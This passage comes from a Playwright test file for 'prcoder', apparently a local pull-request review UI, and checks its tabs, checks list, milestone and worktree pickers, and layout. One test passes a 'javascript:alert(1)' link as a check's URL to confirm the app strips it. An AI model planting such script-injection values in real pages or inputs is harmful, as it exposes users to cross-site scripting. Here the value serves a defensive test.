  // or Korean Mac types with Option, and from the terminal it folds the diff
  // (typesSymbol in public/keys.js says why).
  await openFile(fresh);
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+KeyG');
  await fresh.waitForFunction(() => document.querySelector('main').classList.contains('diff-off'));
  await fresh.close();
});

// Where the key types ] without Option too, as / does on a Greek Mac, Option
// added nothing the agent needs, so the terminal's Alt+] switches the tab.
test('Alt+] that types what ] types alone on a Mac switches the tab from the terminal', { skip }, async () => {
  const fresh = await newPage({ platform: 'MacIntel', init: layoutMap({ BracketRight: ']' }) });
  await fresh.locator('#queue-body .tab[data-tab="issues"]').waitFor();
  assert.notEqual(await fresh.locator('#queue-body .tab.on').getAttribute('data-tab'), 'pulls');
  await fresh.locator('#term-host').click();
  await fresh.keyboard.press('Alt+BracketRight');
  await fresh.waitForSelector('#queue-body .tab.on[data-tab="pulls"]');
  await fresh.close();
});

// The PR #N tab is everything the description points at, in three folds: the
// checklist, the mentions as the Issues tab draws them, and the issues it
// closes, dimmed and with nothing to drag. Its count is the unticked boxes
// plus the mentions not known to be closed -- every mention until the
// listing lands, then the open ones.
test('the PR #N tab holds the checklist, the mentions and what it closes, and counts what is open', { skip }, async () => {
  const fresh = await newPage();
  const issues = [
    { number: 7, url: `${REPO}/issues/7`, closes: false, title: 'Per-route locking' },
    { number: 9, url: `${REPO}/issues/9`, closes: false, title: 'An old one' },
    { number: 8, url: `${REPO}/issues/8`, closes: true, title: 'Lock per route' },
  ];
  let answer;
  const asked = new Promise((res) => { answer = res; });
  await fresh.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, issues } } }));
  await fresh.route('**/api/issues', async (r) => {
    await asked;
    return r.fulfill({ json: { ...EMPTY_ISSUES, mentions: [
      { number: 7, title: 'Per-route locking', state: 'OPEN', kind: 'issue', url: `${REPO}/issues/7`, updatedAt: '2026-10-02T00:00:00Z' },
      { number: 9, title: 'An old one', state: 'CLOSED', kind: 'issue', url: `${REPO}/issues/9`, updatedAt: '2026-10-01T00:00:00Z' },
    ] } });
  });
  await fresh.reload();
  await fresh.waitForSelector('#queue-body .tab[data-tab="pr"]');
  const label = () => fresh.locator('#queue-body .tab[data-tab="pr"]').textContent();
  assert.equal(await label(), 'PR #12 (4)', 'two boxes to tick and two mentions, before the listing says which are open');
  await fresh.locator('#queue-body .tab[data-tab="pr"]').click();
  const parts = () => fresh.$$eval('#queue-body .pr-parts .fold.part', (gs) => gs.map((g) =>
    `${g.dataset.group}|${g.querySelector('h3').textContent.replace(/\s+/g, ' ').trim()}|${g.open ? 'open' : 'closed'}|${g.querySelectorAll('.item').length}`));
  assert.deepEqual((await parts()).map((p) => p.split('|')[0]), ['tasks', 'mentioned', 'closes']);
  assert.equal(await fresh.locator('[data-group="mentioned"] .item .text').first().textContent(), '…', 'a mention not looked up yet');
  answer();
  await fresh.waitForSelector('[data-group="mentioned"] .item.closed');
  assert.equal(await label(), 'PR #12 (3)', 'the closed mention drops out');
  assert.deepEqual(await parts(), ['tasks|Checklist 2|open|3', 'mentioned|Mentions 2|open|2', 'closes|Closes 1|open|1']);
  const closes = fresh.locator('[data-group="closes"] .item');
  assert.deepEqual(await closes.evaluateAll((ls) => ls.map((l) => [l.classList.contains('closes'), l.querySelector('.text').textContent, l.querySelector('.grip')?.getAttribute('draggable') ?? null, l.querySelector('.tag').textContent])),
    [[true, 'Lock per route', null, '#8']]);
  assert.equal(await fresh.locator('[data-group="mentioned"] .item.closed .text').textContent(), 'An old one · closed');
  // The tags take their state's colour and tooltip, as Local's do, and not
  // the word: the title has already said it.
  assert.deepEqual(await fresh.locator('[data-group="mentioned"] .item .tag').evaluateAll((ts) => ts.map((t) => [t.textContent, t.className, t.title])),
    [['#7', 'tag issue open', 'open'], ['#9', 'tag issue done', 'closed as completed']]);
  // A fold closed stays closed across the poll's repaint.
  await fresh.locator('[data-group="closes"] summary').click();
  await fresh.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
  await fresh.waitForTimeout(200);
  assert.equal((await parts())[2].split('|')[2], 'closed');
  await fresh.close();
});

// The poll repaints the whole description whenever anything on the pull request
// moved, and the text of a line is there to be copied.
// On Playwright's clock: a return to the tab polls no sooner than ten seconds
// after the last poll (visibilitychange in app.js), and the fast-forward is
// those ten seconds, which on the wall clock were most of this test's time.
test('a selection in the description survives a repaint, unless its text moved', { skip }, async () => {
  const fresh = await newPage({ clock: true });
  const select = () => fresh.evaluate(() => {
    const [from, to] = [...document.querySelectorAll('#pr-body .md > p, #pr-body .md blockquote')].map((n) => n.firstChild);
    getSelection().setBaseAndExtent(from, 3, to, 2);
    return getSelection().toString();
  });
  const repaint = async (next) => {
    await fresh.evaluate(() => { document.querySelector('#pr-body .md').dataset.old = '1'; });
    await fresh.unroute('**/api/status');
    await fresh.route('**/api/status', (r) => r.fulfill({ json: next }));
    await fresh.evaluate(() => document.dispatchEvent(new Event('visibilitychange')));
    await fresh.clock.fastForward(10_000);
    // The fast-forward is already past the timer, so a wait longer than this
    // is a repaint that is not coming, not a slow one.
    await fresh.waitForSelector('#pr-body .md:not([data-old])', { timeout: 10_000 });
  };
  const selected = await select();
  assert.ok(selected.length > 5, selected);
  await repaint({ ...status, pr: { ...pr, updatedAt: '2026-09-20T00:00:00Z' } });
  assert.equal(await fresh.evaluate(() => getSelection().toString()), selected);
  assert.equal(await fresh.evaluate(() => document.querySelector('#pr-body').contains(getSelection().anchorNode)), true);

  // Text put in above it: the same offset is now other words, and selecting
  // those would be worse than selecting nothing.
  await repaint({ ...status, pr: { ...pr, updatedAt: '2026-09-21T00:00:00Z', body: `Something new first.\n\n${pr.body}` } });
  assert.equal(await fresh.evaluate(() => getSelection().toString()), '');
  await fresh.close();
});

test('the issues the description mentions are listed below it, titled', { skip }, async () => {
  assert.deepEqual(await page.locator('.issues-label').allTextContents(), ['Mentions']);
  const row = page.locator('.issues a').first();
  assert.equal(await row.textContent(), '#7 Per-route locking');
  assert.equal(await row.getAttribute('href'), `${REPO}/issues/7`);
});

// A closing reference's `owner/repo#N` has no bound on its length, and it sat
// on one line in a column as wide as its widest label: the titles were pushed
// out of a narrow pane, those of the short rows beside it too.
test('a long label in another repository wraps, and leaves the titles room', { skip }, async () => {
  const repo = 'some-long-organisation/some-long-repository-name';
  const issues = [
    { number: 1234, url: `https://github.test/${repo}/issues/1234`, closes: true, repo, title: 'Fix the far side', kind: 'issue' },
    { number: 7, url: `${REPO}/issues/7`, closes: true, title: 'Per-route locking', kind: 'issue' },
    { number: 27, url: `${REPO}/pull/27`, closes: true, title: 'Queue tabs', kind: 'pull' }];
  const fresh = await newPage({ st: { ...status, pr: { ...pr, issues } } });
  await fresh.locator('#pr').evaluate((p) => { p.style.flex = '0 0 375px'; p.style.width = '375px'; });
  const { width, overflow, label, short, title } = await fresh.locator('.issues').evaluate((g) => ({
    width: g.clientWidth,
    overflow: g.scrollWidth - g.clientWidth,
    label: g.querySelector('a .num').getBoundingClientRect().width,
    short: [...g.querySelectorAll('a:not(:first-of-type) .num')].map((n) => n.getBoundingClientRect().height),
    title: g.querySelector('a .ttl').getBoundingClientRect().width,
  }));
  assert.ok(width <= 400, `the pane is narrow here: ${width}px`);
  assert.equal(overflow, 0);
  assert.ok(label <= width / 2, `the label takes ${label} of ${width}px`);
  assert.ok(title >= width / 3, `the title has ${title} of ${width}px`);
  // The whole label is still there, and a short one stays on its line.
  assert.equal(await fresh.locator('.issues a .num').first().textContent(), `${repo}#1234`);
  assert.equal(short[0], short[1]);
  await fresh.close();
});

// A bare #N is an issue or a pull request, and the list says which, as the
// queue's tag does. An unknown kind -- the title lookup failed -- is a number.
test('a mention that is a pull request is numbered PR #N', { skip }, async () => {
  const issues = [
    { number: 7, url: `${REPO}/issues/7`, closes: false, title: 'Per-route locking', kind: 'issue' },
    { number: 27, url: `${REPO}/pull/27`, closes: false, title: 'Queue tabs', kind: 'pull' },
    { number: 30, url: `${REPO}/issues/30`, closes: false, title: null, kind: null }];
  const fresh = await newPage({ st: { ...status, pr: { ...pr, issues } } });
  assert.deepEqual(await fresh.locator('.issues .num').allTextContents(), ['#7', 'PR #27', '#30']);
  await fresh.close();
});

// Its own page: the shared one has had a box ticked above.
test('the tab carries the task count', { skip }, async () => {
  const fresh = await newPage();
  const tabs = await fresh.locator('#pr-head .tab').allTextContents();
  assert.ok(tabs.includes('Detail (1/3)'), JSON.stringify(tabs));
  // Stack's count is pull requests, not work left, so it has nothing to fill.
  assert.equal(await fresh.locator('#pr-head .tab', { hasText: 'Stack' }).locator('.mark').count(), 0);
  await fresh.close();
});

// A finished count keeps its numbers and its mark turns into the green ✓
// circle; the ✓ glyph alone, in the tab's dim grey, was too faint to see. Read
// off the computed ::after, since the class only promises the stylesheet draws
// it, and the name is asserted exactly so the ✓ is not read out beside `(2/2)`.
// A Checks tab where everything passed is the same circle as any other. The
// mark leads the tab, on every tab, so it is the button's first child.
test('a tab with nothing left keeps its count and leads with a green ✓ circle', { skip }, async () => {
  const p = await newPage({ st: { ...status, pr: { ...pr,
    files: files.map((f) => ({ ...f, viewed: true })),
    checks: rollup([{ workflowName: 'CI', name: 'test', conclusion: 'SUCCESS' }]) } } });
  const circle = (name) => p.locator('#pr-head .tab', { hasText: name }).evaluate((el) => {
    const m = el.querySelector('.mark');
    const s = m && getComputedStyle(m);
    return { text: el.textContent, mark: m?.className ?? null, first: el.firstChild === m,
      glyph: !!m && /✓/.test(getComputedStyle(m, '::after').content),
      filled: !!m && s.backgroundColor !== 'rgba(0, 0, 0, 0)', round: !!m && parseFloat(s.borderTopLeftRadius) > 0 };
  });
  const done = { mark: 'mark full', first: true, glyph: true, filled: true, round: true };
  assert.deepEqual(await circle('Files'), { text: 'Files (2/2)', ...done });
  assert.deepEqual(await circle('Checks'), { text: 'Checks (1/1)', ...done });
  // Detail's mark is a pie like Files', filling by boxes ticked.
  const detail = await circle('Detail');
  assert.deepEqual([detail.mark, detail.first, detail.glyph], ['mark', true, false], 'Detail (1/3) is a pie, not done');
  assert.equal(await p.locator('#pr-head .tab', { hasText: 'Detail' }).locator('.mark').evaluate((m) => m.style.getPropertyValue('--p')),
    String(1 / 3));
  assert.equal(await p.getByRole('button', { name: 'Files (2/2)', exact: true }).count(), 1);
  assert.equal(await p.getByRole('button', { name: 'Checks (1/1)', exact: true }).count(), 1);
  // A row too narrow for its tabs wraps whole tabs, never a label inside one
  // (`#pr-head .tab` says why). Squeezed rather than measured at the default
  // width, where whether it fits is a pixel or two that differs by font.
  const rows = await p.$eval('#pr-head .tabs', (row) => {
    row.style.width = '200px';
    const tabs = [...row.querySelectorAll('.tab')];
    return { heights: new Set(tabs.map((t) => t.offsetHeight)).size, lines: new Set(tabs.map((t) => t.offsetTop)).size };
  });
  assert.equal(rows.heights, 1, 'every tab is one line tall');
  assert.ok(rows.lines > 1, 'and the row wrapped between them');
  await p.close();
});

// The shared fixture has no checks, and a PR with none draws no Checks tab --
// which is the first thing asserted -- so the tab needs a page of its own.
// One check per state, and one per kind of link: a run's own, none at all, and
// a `javascript:` one that rollup() drops (docs/Security.md). The last step is
// the poll that empties the list while you are on the tab, which has to put
// you back on Detail rather than on a tab that is no longer drawn.
test('the Checks tab lists each check, and a poll that empties it moves you to Detail', { skip }, async () => {
  assert.equal(await page.locator('#pr-head .tab', { hasText: 'Checks' }).count(), 0, 'no checks, no tab');
  const checks = rollup([
    { workflowName: 'CI', name: 'test', conclusion: 'SUCCESS', detailsUrl: `${REPO}/actions/runs/1` },
    { context: 'deploy', state: 'PENDING' },
    { context: 'lint', state: 'FAILURE', targetUrl: 'javascript:alert(1)' },
  ]);
  const withChecks = { ...status, pr: { ...pr, checks } };
  const p = await newPage({ st: withChecks });
  const tab = p.locator('#pr-head .tab', { hasText: 'Checks' });
  assert.equal(await tab.textContent(), 'Checks (1/3)');
  assert.equal(await p.getByRole('button', { name: 'Checks (1/3): 1 failed, 1 pending', exact: true }).count(), 1,
    'the name says in words what the mark says in shape');
  assert.equal(await tab.locator('.mark').getAttribute('class'), 'mark fail', 'a failure beats a pending check');
  await tab.click();
  assert.deepEqual(await p.locator('#pr-body .check-name').allTextContents(), ['CI / test', 'deploy', 'lint']);
  assert.deepEqual(await p.locator('#pr-body .check-state').allTextContents(), ['pending', 'failed'],
    'a word beside every check that did not pass');
  assert.deepEqual(await p.locator('#pr-body .check').evaluateAll((rs) => rs.map((r) => r.querySelector('.mark').getAttribute('aria-label'))),
    ['passed', null, null], 'and a passed one is named by its mark, so a screen reader hears it passed');
  assert.deepEqual(await p.$$eval('#pr-body .check a', (as) => as.map((a) => a.getAttribute('href'))),
    [`${REPO}/actions/runs/1`], 'only the http(s) link is a link');
  // Shape, not only colour: read off the computed ::before, since the class is
  // only a promise that the stylesheet draws something different for it.
  const marks = await p.$$eval('#pr-body .check .mark', (ms) => ms.map((m) => {
    const s = getComputedStyle(m);
    return { filled: s.backgroundImage === 'none' && s.backgroundColor !== 'rgba(0, 0, 0, 0)',
      ring: s.boxShadow !== 'none', glyph: getComputedStyle(m, '::after').content.match(/[✓✕]/)?.[0] ?? null };
  }));
  assert.deepEqual(marks, [
    { filled: true, ring: false, glyph: '✓' },
    { filled: false, ring: true, glyph: null },
    { filled: true, ring: false, glyph: '✕' },
  ], 'a ✓ disc passed, a ring is pending, a ✕ disc failed');

  await p.route('**/api/status', (r) => r.fulfill({ json: { ...withChecks, pr: { ...pr, checks: rollup([]) } } }));
  const polled = p.waitForResponse('**/api/status');
  await p.click('#pr-refresh');
  await polled;
  await p.locator('#pr-head .tab.on', { hasText: 'Detail' }).waitFor();
  assert.equal(await tab.count(), 0);
  assert.equal(await p.locator('#pr-body .md').count(), 1, 'the description is back');
  await p.close();
});

// The one row that is not CI: whether the branch merges, which rollup() puts
// first. It is what gives a pull request with no CI a Checks tab at all, it
// has no run to link to, and it says `conflicts` or `checking` where a check
// says `failed` or `pending`.
test('the Checks tab leads with whether the branch merges, in that row\'s own words', { skip }, async () => {
  const ci = [{ workflowName: 'CI', name: 'test', conclusion: 'SUCCESS', detailsUrl: `${REPO}/actions/runs/1` }];
  const withMerge = (list, mergeable) => ({ ...status, pr: { ...pr, checks: rollup(list, mergeable) } });
  const p = await newPage({ st: withMerge(ci, 'CONFLICTING') });
  const tab = p.locator('#pr-head .tab', { hasText: 'Checks' });
  assert.equal(await tab.textContent(), 'Checks (1/2)');
  assert.equal(await p.getByRole('button', { name: 'Checks (1/2): Mergeable conflicts', exact: true }).count(), 1);
  assert.equal(await tab.locator('.mark').getAttribute('class'), 'mark fail', 'a conflict is the tab\'s red ✕');
  await tab.click();
  const rows = () => p.locator('#pr-body .check').evaluateAll((rs) => rs.map((r) =>
    [r.querySelector('.check-name').textContent, r.querySelector('.check-state')?.textContent ?? null,
      r.querySelector('.mark').className, r.querySelector('a.check-name') ? 'link' : 'text']));
  assert.deepEqual(await rows(), [['Mergeable', 'conflicts', 'mark fail', 'text'], ['CI / test', null, 'mark full', 'link']]);

  const repoll = async (st) => {
    await p.route('**/api/status', (r) => r.fulfill({ json: st }));
    const polled = p.waitForResponse('**/api/status');
    await p.click('#pr-refresh');
    await polled;
  };
  // GitHub has not worked it out yet, as after a push: a ring, and its own word for it.
  await repoll(withMerge(ci, 'UNKNOWN'));
  await p.locator('#pr-body .check-state', { hasText: 'checking' }).waitFor();
  assert.deepEqual((await rows())[0], ['Mergeable', 'checking', 'mark pend', 'text']);
  assert.equal(await p.getByRole('button', { name: 'Checks (1/2): Mergeable checking', exact: true }).count(), 1);
  // And with no CI, it is the tab's one row.
  await repoll(withMerge([], 'MERGEABLE'));
  await p.locator('#pr-head .tab', { hasText: 'Checks (1/1)' }).waitFor();
  assert.deepEqual(await rows(), [['Mergeable', null, 'mark full', 'text']]);
  await p.close();
});

// The repository is the one link in the head with no bound on its width, which
// is why it is last in the row: in the middle it wrapped the row and moved the
// three lists around with it, and at the end there is nothing after it to move.
// Asserted as a place in the DOM, and then as where it lands: this fixture's
// 44-character slug does not fit beside the four at the default width, so it
// wraps -- whole, onto a line of its own, which is where it may clip.
test('the repository ends the row, and a long one wraps whole under it', { skip }, async () => {
  assert.deepEqual(await page.locator('#pr-head .pr-links > a').allTextContents(),
    ['PR #12', 'issues', 'pulls', 'milestones', 'heal-data-stewards/heal-vlmd-AI-pipeline']);
  const repo = page.locator('#pr-head .pr-links > a:last-child');
  assert.equal(await repo.getAttribute('class'), 'pr-repo');
  assert.equal(await repo.getAttribute('href'), REPO);
  assert.equal(await repo.getAttribute('title'), 'heal-data-stewards/heal-vlmd-AI-pipeline');
  const top = (sel) => page.$eval(sel, (el) => Math.round(el.getBoundingClientRect().top));
  assert.ok(await top('#pr-head .pr-repo') > await top('#pr-head .pr-links .primary'), 'a long slug should wrap');
  const chip = await page.$eval('#pr-head .pr-repo', (el) => ({ scroll: el.scrollWidth, client: el.clientWidth }));
  assert.equal(chip.scroll, chip.client, `wrapped, it has the line to itself and is whole, ${JSON.stringify(chip)}`);
});

// And the reason it moved into the row: a slug that fits shares the line with
// the four rather than costing the head a line of its own. `o/r` is the short
// end, and `gaurav/prcoder` behaves the same at the default width.
test('a short repository shares the row with the four links', { skip }, async () => {
  const short = 'https://github.com/o/r';
  const p = await newPage({ st: { ...status, nameWithOwner: 'o/r', pr: { ...pr, url: `${short}/pull/12` } } });
  // Centres, not tops: the chip's border and padding make it a few pixels
  // taller than a plain link, and the row centres them on one line.
  const mid = (sel) => p.$eval(sel, (el) => { const b = el.getBoundingClientRect(); return Math.round(b.top + b.height / 2); });
  assert.equal(await p.locator('#pr-head .pr-repo').textContent(), 'o/r');
  assert.equal(await mid('#pr-head .pr-repo'), await mid('#pr-head .pr-links a:not(.primary)'));
  await p.close();
});

// The pickers (picker.js): the switcher in the PR pane's header (`pr-switch`)
// and the milestone viewer's (`milestone`). A picker's list is on <body>, not
// beside its button, and its rows are drawn as it opens, so these open it to
// read them.
const popOf = (id) => `.picker-pop[data-picker="${id}"]`;
const isPickerOpen = async (p, id) => (await p.locator(`${popOf(id)}:popover-open`).count()) === 1;
const openPicker = async (p, id) => {
  if (!await isPickerOpen(p, id)) await p.locator(`button[data-picker="${id}"]`).click();
  await p.waitForSelector(`${popOf(id)}:popover-open`);
};
/** Each row's text, without the due date a milestone's row says after it. */
const pickerRows = async (p, id) => {
  await openPicker(p, id);
  return p.locator(`${popOf(id)} [role=option] .picker-text`).allTextContents();
};
const pickRow = async (p, id, key) => {
  await openPicker(p, id);
  await p.locator(`${popOf(id)} [role=option][data-key="${key}"]`).click();
};
/**
 * The switcher's rows as the list shows them, a stacked one indented under
 * the one it is built on. Opens the list to read them, and shuts it again
 * unless `keep`.
 */
const switcherLabels = async (p, { keep = false } = {}) => {
  await openPicker(p, 'pr-switch');
  const rows = await p.$$eval(`${popOf('pr-switch')} [role=option]`, (rs) => rs.map((r) =>
    `${'  '.repeat(Number(r.dataset.depth ?? 0))}${r.querySelector('.picker-text').textContent}`));
  if (!keep) await p.keyboard.press('Escape');
  return rows;
};
const ML = '#pr-head .pr-milestone';
const VP = '#pr-body .ms-pick button.picker';
/** The viewer, opened from the milestone line if it is not showing. */
const openViewer = async (p) => {
  if (await p.locator(ML).getAttribute('aria-expanded') !== 'true') await p.locator(ML).click();
  await p.waitForSelector('#pr-body .ms-pick');
};
/** The milestone the viewer is looking at: its number, or '' for none. */
const milestoneOn = (p) => p.locator(VP).getAttribute('data-on');
/** The viewer's rows, by number in the order drawn, and its headings as they read. */
const viewerRows = (p) => p.$$eval('#pr-body .ms-row', (rs) => rs.map((r) => Number(r.dataset.number)));
const viewerHeads = (p) => p.$$eval('#pr-body .ms-head', (hs) => hs.map((h) =>
  [...h.querySelectorAll('[class^="level-"]')].map((s) => s.textContent).join(' · ')));
/** A CSS colour as the browser computes it, for comparing with a token. */
const colourOf = (p, value) => p.evaluate((c) => { const d = document.createElement('i'); d.style.color = c; document.body.append(d);
  const out = getComputedStyle(d).color; d.remove(); return out; }, value);
const token = (p, name) => p.evaluate((n) => getComputedStyle(document.documentElement).getPropertyValue(n).trim(), name);
// A computed style of the element `sel` finds, found and read in one step in
// the page. `page.$eval` and `locator.evaluate` find the element in one round
// trip and run on it in the next, and the pane and the milestone viewer build
// new elements on every render: a render between the two leaves the handle on
// a detached element, whose computed style is ''. That failed CI in run
// 47006703578 (2026-12-03 UTC), the viewer redrawing when the milestone it was
// moved to arrived.
// `prop` is the property's CSS name -- `background-color`, not
// `backgroundColor` -- so that a custom property such as `--level-2` reads
// the same way. A selector that finds nothing throws, naming it, as
// `page.$eval` did, so a missing element does not read as a wrong colour.
const styleOf = (p, sel, prop) => p.evaluate(([s, k]) => {
  const e = document.querySelector(s);
  if (!e) throw new Error(`styleOf: nothing matches ${s}`);
  return getComputedStyle(e).getPropertyValue(k).trim();
}, [sel, prop]);
const onFour = { ...status, pr: { ...pr, milestone: { number: 4, title: 'Needed soon', dueOn: null } } };

// The milestone line is above the state on a pull request in a repository
// with open milestones: one line that is a button, not the picker it was. On
// no milestone it is a yellow dot and the words, a nudge and nothing more.
test('the milestone line is above the state: a yellow dot and No milestone on a pull request on none', { skip }, async () => {
  const rows = await page.$$eval('#pr-head > *', (rs) => rs.map((r) => r.className));
  assert.equal(rows.indexOf('pr-milestone untriaged') + 1, rows.indexOf('meta pr-state'), rows.join(' | '));
  await page.waitForSelector(`${ML}[data-listed]`);
  assert.equal(await page.locator(ML).evaluate((l) => l.tagName), 'BUTTON');
  assert.equal(await page.locator(ML).getAttribute('aria-expanded'), 'false');
  assert.equal(await page.locator(`${ML} .ms-name`).textContent(), 'No milestone');
  assert.equal(await page.locator(`${ML} .mark`).count(), 0, 'no pie of nothing');
  assert.equal(await page.locator(`${ML} .due`).count(), 0);
  assert.equal(await page.locator('#pr-head button.picker[data-picker="milestone"]').count(), 0, 'the picker is in the viewer');
  const dot = await styleOf(page, `${ML} .ms-dot`, 'background-color');
  assert.equal(dot, await colourOf(page, await token(page, '--warn')));
});

// What /api/worktrees answers: the main working copy, the worktree this
// prcoder is in, one with a prcoder of its own running, and one with none.
const WORKTREES = [
  { path: '/r/pipeline', name: 'pipeline', branch: 'main', main: true, here: false, prunable: false, url: null },
  { path: '/w/topic', name: 'topic', branch: 'topic', main: false, here: true, prunable: false, url: null },
  { path: '/w/other', name: 'other', branch: 'other-work', main: false, here: false, prunable: false, url: 'http://localhost:10999', tabs: 2 },
  { path: '/w/pr-7', name: 'pr-7', branch: null, main: false, here: false, prunable: false, url: null },
];
// One whose directory was deleted without `git worktree remove`: still listed.
const GONE = { path: '/w/old', name: 'old', branch: 'old-work', main: false, here: false, prunable: true, url: null };
const WT = '#pr-head .pr-worktree button.picker';

// A repository with one working copy has no worktree line; with more, the
// line is under the milestone's, says which one this prcoder is in, and a
// pick of another says where its prcoder is rather than moving this one.
test('the worktree line is under the milestone, and a pick says where that working copy\'s prcoder is', { skip }, async () => {
  assert.equal(await page.locator('#pr-head .pr-worktree').count(), 0, 'one working copy: no line');
  const p = await newPage({ worktrees: WORKTREES, init: stubClipboard });
  await p.waitForSelector(WT);
  const rows = await p.$$eval('#pr-head > *', (els) => els.map((e) => e.className));
  assert.deepEqual(rows.slice(rows.indexOf('pr-milestone untriaged')), ['pr-milestone untriaged', 'meta pr-worktree', 'meta pr-state', 'tabs']);
  assert.equal(await p.locator(`${WT} .picker-value`).textContent(), 'topic');
  assert.equal(await p.locator(WT).getAttribute('aria-label'), 'working copy: topic');
  assert.deepEqual([await p.locator(WT).getAttribute('data-copies'), await p.locator(WT).getAttribute('data-running')], ['4', '1']);
  assert.match(await p.locator('#pr-head .pr-worktree a').getAttribute('href'), /\/docs\/Worktrees\.md$/);
  assert.deepEqual(await pickerRows(p, 'worktree'), ['pipeline (main working copy)', 'topic', 'other', 'pr-7']);
  assert.deepEqual(await p.locator(`${popOf('worktree')} .picker-detail`).allTextContents(),
    ['main · no prcoder running', 'topic · here', 'other-work · prcoder running, 2 tabs open', 'detached HEAD · no prcoder running']);
  assert.equal(await p.locator(`${popOf('worktree')} [data-key="/w/topic"]`).getAttribute('aria-current'), 'true');
  // The one this prcoder is in is no pick.
  await pickRow(p, 'worktree', '/w/topic');
  assert.equal(await p.locator('#notices > li').count(), 0);
  // One with a prcoder running: the link to it, and why it was not opened.
  const line = '#notices > li[data-kind="worktree"]';
  await pickRow(p, 'worktree', '/w/other');
  assert.match(await p.locator(`${line} .text`).textContent(), /^other \(on other-work\) has a prcoder running, with 2 tabs open\. A new tab starts a new coding agent there: /);
  assert.equal(await p.locator(`${line} a`).getAttribute('href'), 'http://localhost:10999');
  // One with none: the command that starts it, in place of the last notice.
  await pickRow(p, 'worktree', '/w/pr-7');
  assert.equal(await p.locator(line).count(), 1);
  assert.match(await p.locator(`${line} .text`).textContent(), /^No prcoder is running in pr-7\. To start one, in a terminal: cd \/w\/pr-7 && prcoder$/);
  // Its Copy puts the command on the clipboard, and takes the line away; one
  // the browser refuses is offered again, with no word of a drag, and says the
  // command, since the line that held it is gone.
  await p.evaluate(() => { window.refuseClipboard = true; });
  await p.locator(`${line} button.act`).click();
  const refusal = p.locator('#notices > li[data-kind="clipboard"]');
  assert.equal(await refusal.locator('.text').textContent(), 'The browser refused to copy `cd /w/pr-7 && prcoder`.');
  assert.equal(await p.locator(line).count(), 0);
  await p.evaluate(() => { window.refuseClipboard = false; });
  await refusal.locator('button.act').click();
  await refusal.waitFor({ state: 'detached' });
  assert.deepEqual(await p.evaluate(() => window.copiedText), ['cd /w/pr-7 && prcoder']);
  assert.equal(await p.locator(`${WT} .picker-value`).textContent(), 'topic', 'still in the one it was started in');
  // Found by the branch as well as the directory's name.
  await openPicker(p, 'worktree');
  await p.keyboard.type('other-work');
  assert.deepEqual(await p.locator(`${popOf('worktree')} [role=option] .picker-text`).allTextContents(), ['other']);
  await p.keyboard.press('Escape');
  await p.close();

  // One with no tab open is likely forgotten: the row says so, and the link
  // is the way back in rather than a second session.
  const idle = await newPage({ worktrees: WORKTREES.map((w) => (w.name === 'other' ? { ...w, tabs: 0 } : w)) });
  await idle.waitForSelector(WT);
  await openPicker(idle, 'worktree');
  assert.equal(await idle.locator(`${popOf('worktree')} [data-key="/w/other"] .picker-detail`).textContent(), 'other-work · prcoder running, no tab open');
  await idle.keyboard.press('Escape');
  await pickRow(idle, 'worktree', '/w/other');
  assert.match(await idle.locator(`${line} .text`).textContent(), /^other \(on other-work\) has a prcoder running, with no tabs open\. A new tab starts a new coding agent there: /);
  await idle.close();

  // One git still lists with its directory gone says so, and how to forget it.
  const q = await newPage({ worktrees: [...WORKTREES, GONE] });
  await q.waitForSelector(WT);
  await openPicker(q, 'worktree');
  assert.equal(await q.locator(`${popOf('worktree')} [data-key="/w/old"] .picker-detail`).textContent(), 'old-work · directory gone');
  await pickRow(q, 'worktree', '/w/old');
  assert.match(await q.locator(`${line} .text`).textContent(), /^old \(on old-work\) is still listed by git, but its directory is gone: `git worktree prune` forgets it\.$/);
  await q.close();
});

// The branch-only pane has no milestone line, and the worktree line is the
// last of its head.
test('a branch with no pull request has the worktree line too', { skip }, async () => {
  const p = await newPage({ st: { ...status, pr: null }, ready: '#pr-head .pr-branch-name', worktrees: WORKTREES });
  await p.waitForSelector(WT);
  const rows = await p.$$eval('#pr-head > *', (els) => els.map((e) => e.className));
  assert.equal(rows.at(-1), 'meta pr-worktree', rows.join(' | '));
  assert.equal(await p.locator(`${WT} .picker-value`).textContent(), 'topic');
  await p.close();
});

// On a milestone the line is its title behind the pie of how much of it is
// done, drawn from the counts the picker's list carries; one the list lacks,
// a closed one, has its title and no pie.
test('a pull request on a milestone says which on the line, behind the pie of how much of it is done', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.waitForSelector(`${ML}[data-listed] .mark`);
  assert.equal(await p.locator(ML).getAttribute('class'), 'pr-milestone');
  assert.equal(await p.locator(`${ML} .ms-name`).textContent(), 'Needed soon');
  assert.equal(await p.locator(`${ML} .ms-dot`).count(), 0);
  assert.equal(Number(await p.$eval(`${ML} .mark`, (m) => m.style.getPropertyValue('--p'))).toFixed(3), (5 / 11).toFixed(3));
  assert.match(await p.locator(ML).getAttribute('title'), /^Needed soon, 5 of 11 done: 2 pull requests merged, 3 issues closed\. /);
  assert.equal(await p.locator(`${ML} .due`).count(), 0, 'an undated milestone has no due date');
  await p.close();

  const q = await newPage({ st: { ...status, pr: { ...pr, milestone: { number: 7, title: 'v0.1', dueOn: null } } } });
  await q.waitForSelector(`${ML}[data-listed]`);
  assert.equal(await q.locator(`${ML} .ms-name`).textContent(), 'v0.1');
  assert.equal(await q.locator(`${ML} .mark`).count(), 0);
  // The viewer opens on it, linked, with its own row in the picker.
  await openViewer(q);
  assert.equal(await milestoneOn(q), '7');
  assert.equal(await q.locator(`${VP} .picker-value`).textContent(), 'v0.1');
  assert.equal(await q.locator('#pr-body .ms-pick a').getAttribute('href'), `${REPO}/milestone/7`);
  assert.deepEqual(await pickerRows(q, 'milestone'), ['No milestone', 'v1.0', 'Needed soon', 'Not urgent', 'v0.1']);
  const own = q.locator(`${popOf('milestone')} [data-key="7"]`);
  assert.equal(await own.getAttribute('aria-current'), 'true');
  assert.equal(await own.getAttribute('aria-selected'), 'true');
  await q.close();
});

// A dated milestone says when it is due on the line, as the queue's milestone
// lines do, and in the picker's list in the same words and the same red.
test('a dated milestone says when it is due at the end of the line', { skip }, async () => {
  const p = await newPage({ st: { ...status, pr: { ...pr, milestone: { number: 2, title: 'v0.1', dueOn: '2020-01-01T00:00:00Z' } } } });
  const due = p.locator(`${ML} > .due`);
  assert.equal(await due.getAttribute('class'), 'due overdue');
  assert.match(await due.textContent(), /^due \d+ years ago$/);
